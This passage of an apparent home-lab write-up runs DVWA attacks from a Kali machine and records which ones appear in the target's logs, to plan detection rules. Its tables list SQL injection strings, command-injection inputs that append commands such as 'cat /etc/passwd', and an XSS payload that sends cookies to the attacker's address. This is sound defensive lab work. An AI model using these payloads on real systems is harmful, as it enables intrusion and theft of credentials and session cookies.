| 3 | `1' OR '1'='1` | 22:14:19 | 200 | 1854 | Query changed, more rows returned |
| 4 | `1' ORDER BY 2-- -` | 22:14:29 | 200 | 1807 | Column count probe |
| 5 | `1' UNION SELECT user, password FROM users-- -` | 22:14:44 | 200 | 1988 | Data from a second table in the result |

Expected: five GET requests to `/vulnerabilities/sqli/`, with the quote encoded as `%27` in the query string for the attack inputs.

Observed: all five are in the access log, with the quote shown as `%27`. Two details matter for detection:

- The error in variant 2 returned status 200, not 500. A rule that only looks for server errors would miss the start of this attack.
- Each request has a `Referer` header that points at the previous page. The sequence of referrers shows the attacker working through the steps, which will help with correlation later.

Search used: `host.name : "target-node" and message : "sqli"`. Adding `message : "%27"` narrows it to the attack variants.

<img src="docs/screenshots/24_discover_sqli.png" alt="Discover showing the SQL injection requests from Kali with %27 in the query string" width="900">

#### 4. Command injection (T1190)
On the Command Injection page at Security Level Low, I submitted five inputs. Each one starts with `127.0.0.1;`, so a second command runs after the first.

```
date -R
# five submissions in the browser
date -R
```

| # | Input | Time (Discover) | Response size | Observation |
|---|---|---|---|---|
| 1 | `127.0.0.1; id` | 22:28:26 | 1919 | Shows `uid=33(www-data)` |
| 2 | `127.0.0.1; whoami` | 22:29:00 | 1903 | Same user, different tool |
| 3 | `127.0.0.1; uname -a` | 22:29:24 | 1987 | Kernel and architecture |
| 4 | `127.0.0.1; cat /etc/passwd` | 22:29:30 | 2256 | Account list, the largest response |
| 5 | `127.0.0.1; ls -la /var/www/html` | 22:30:04 | 2208 | Web root listing |

I matched the response sizes to the commands by time order, which is the order I submitted them in. The largest response belongs to the `cat /etc/passwd` request, which fits its output.

Expected: five `POST /vulnerabilities/exec/` requests. I did not expect the payload to appear in the log, because the body of a POST request is not written to the Apache access log.

Observed: five POST requests, all with status 200, and no payloads in the log. The only thing that differs between them is the response size. Search used: `host.name : "target-node" and message : "/vulnerabilities/exec/"`.

**Why the audit search came back empty.** I ran:

```bash
sudo ausearch -k root_exec -i --start recent | tail -n 5
```

It returned nothing, and that is the result I wanted. The `root_exec` rule only matches processes with uid 0. The commands ran as `www-data` (uid 33) inside the container, so the rule had nothing to match. The empty output confirms the gap. It does not mean the commands did not run, because DVWA returned their output to the browser.

Gap: the target logs show that the command endpoint was used, but not which commands were run. The `root_exec` rule does not match these processes, because they run as uid 33 (`www-data`), not uid 0. I did not find any auditd events for processes started inside the container, so I have no evidence yet that the host sees them at all. Phase 8 will test whether a uid 33 rule produces events, before I decide whether this gap can be closed.

#### 5. New local account (T1136.001)
This was one variant: create a user with a home directory, then delete it.

```bash
date -R
sudo useradd -m testuser
id testuser
sudo userdel -r testuser
date -R
```

Result: `uid=1001(testuser) gid=1001(testuser) groups=1001(testuser)`. The deletion printed a harmless warning that no mail spool existed for the user.

Discover, with `host.name : "target-node" and message : "testuser"`, showed the account lifecycle from the system logs (the System integration, not auditd):

- `new group: name=testuser, GID=1001`
- `new user: name=testuser, UID=1001, GID=1001, home=/home/testuser, shell=/bin/sh, from=/dev/pts/0`
- `COMMAND=/usr/sbin/useradd -m testuser`, run by `ubuntu` with sudo
- `delete user 'testuser'`, `removed group 'testuser'` and `removed shadow group 'testuser'`
- `COMMAND=/usr/sbin/userdel -r testuser`, run by `ubuntu` with sudo

The `from=/dev/pts/0` field ties the new account to the terminal session that created it. That is useful for detection later.

I then searched for the auditd events on `/etc/passwd` with `message : "etc_changes" or message : "passwd"`. It returned no results. The wildcard query above is the one that worked. This is an open item: the auditd events for `/etc/passwd`, `/etc/shadow` and `/etc/group` are not confirmed in Discover yet. The key `etc_changes` may be stored in a different field. I will check the field list of the `auditd_manager.auditd` dataset.

Note on syntax: `message : "etc_changes" or message : "passwd"` is not wrapped in parentheses, so the `host.name` filter does not apply to it. Wrapping the `or` part in parentheses fixes that.

#### 6. Cron persistence (T1053.003)
This was one variant: a job in `/etc/cron.d`, which I removed after two minutes.

```bash
date -R
echo "* * * * * root /bin/true" | sudo tee /etc/cron.d/lab-persistence
sleep 120
sudo grep CRON /var/log/syslog | tail -n 3
sudo rm /etc/cron.d/lab-persistence
date -R
```

Observed in syslog:

```
CRON[17700]: (root) CMD (command -v debian-sa1 > /dev/null && debian-sa1 1 1)   <- system job, already running
CRON[17770]: (root) CMD (/bin/true)                                              <- my job, 22:12 UTC
CRON[17778]: (root) CMD (/bin/true)                                              <- my job, 22:13 UTC
```

The first line is a system job that was already running before the test. It belongs in the baseline, because it shows what a normal cron line looks like next to mine. My job ran twice, at 22:12 and 22:13 UTC, before I removed the file. In Discover, `sudo tee` and `sudo rm` appeared as `COMMAND=` lines run by `ubuntu`, and the two `CMD (/bin/true)` lines came from syslog.

The auditd event for the file was tagged `etc_changes`, not `cron_changes`. Both the `/etc` rule and the `/etc/cron.d` rule were loaded, and the `/etc` rule comes first in the policy, so it applied. I checked this against the stored data, not against the kernel documentation, so I treat it as an observation.



#### 7. Reflected cross-site scripting (T1059.007)
On the Reflected XSS page at Security Level Low, I entered five values. The page prints the input back without filtering it.

| # | Input | Time (Discover) | Response size | Observation |
|---|---|---|---|---|
| 1 | `Test` | `[check in Discover]` | `[check in Discover]` | Reference input |
| 2 | `<script>alert(1)</script>` | 23:42:22 | 1773 | Plain script tag |
| 3 | `<img src=x onerror=alert(1)>` | 23:42:36 | 1778 | Event handler, no script tag |
| 4 | `<svg onload=alert(1)>` | `[check in Discover]` | `[check in Discover]` | SVG element with an event handler |
| 5 | `<script>document.location='http://192.168.100.30/?c='+document.cookie</script>` | 23:43:14 | 1808 | Sends the cookies to the attacker |

Expected: GET requests to `/vulnerabilities/xss_r/`, with the payload URL-encoded in the query string, so `<` appears as `%3C`.

Observed: the payloads are in the access log, encoded. Search used:

```
host.name : "target-node" and message : "xss_r" and message : "%3C"
host.name : "target-node" and message : "xss_r" and (message : "*%3Cscript*"  AND "%2Fscript%3E")
```

Two things matter for detection.

First, the payload is visible in the URL. That is why the access log is useful here, while it was not useful for command injection.

Second, the effect of the attack is not on the server. Variant 5 makes the victim's browser send its cookies to `192.168.100.30`, which is Kali. That request never reaches `target-node`, so the target's logs cannot show that the cookies were sent. I did not record on Kali whether the request arrived, so I cannot say whether the cookies were received. This is a gap on the client side, and the target cannot see it.

<img src="docs/screenshots/25_discover_xss.png" alt="Discover showing reflected XSS requests to /vulnerabilities/xss_r/ with encoded payloads" width="900">

#### 8. Summary
| # | Attack | ATT&CK | What the lab recorded | Gap |
|---|---|---|---|---|
| 1 | Port scan | T1046 | UFW BLOCK lines from Kali on lab-net | Counts depend on how fast the kernel logs |
| 2 | SSH password guessing | T1110 | One preauth disconnect, no password attempts | Password login was disabled, so no failures were produced |
| 3 | SQL injection | T1190 | Five GET requests with `%27` | The error response has status 200 |
| 4 | Command injection | T1190 | Five POST requests with no payload | Payloads and the www-data processes are not visible |
| 5 | New local account | T1136.001 | Account lifecycle from the system logs | auditd events for passwd not confirmed |
| 6 | Cron persistence | T1053.003 | Two CMD lines from my job, plus baseline | cron_changes auditd event not confirmed |
| 7 | Reflected XSS | T1059.007 | Five GET requests with encoded payloads | Cookie request goes to Kali, not visible on the target |

#### 9. Result and assessment
- **Result:** The lab recorded network scans, web requests with their payloads in the URL, web requests whose payloads were missing (POST), account and cron changes from the system logs, and a baseline cron job. It did not record password guessing, because the target refused that method.
- **Assessment:** The lab sees the network and the web layer, and the system logs show account changes clearly. It does not see what the web application runs inside its container, and it does not see the browser side of XSS. The Phase 5 audit rules cover only `/etc`, `crontab`, the system cron directory and commands run by root, so anything outside those paths is invisible to them.
- **Problems I hit:**
  1. Hydra refused password authentication, so the planned brute-force data was never created. I documented this as the result.
  2. The first auditd search for `/etc/passwd` returned nothing, because the key was not in the message field. The wildcard query on the system log worked.
  3. My first `or` query was not wrapped in parentheses, so it searched all hosts. The fix is the same as in Phase 5.
- **Open items:** The audit key for `/etc/cron.d` writes is stored in `tags` and is currently `etc_changes`, because the `/etc` rule matches first. The remaining question is whether to run more variants of the account and cron attacks. I kept one variant of each, and Phase 8 uses those.

Phase 8 writes detection rules for what the lab recorded, and tests them against this set of attacks.



----------------Work in Progress------------------
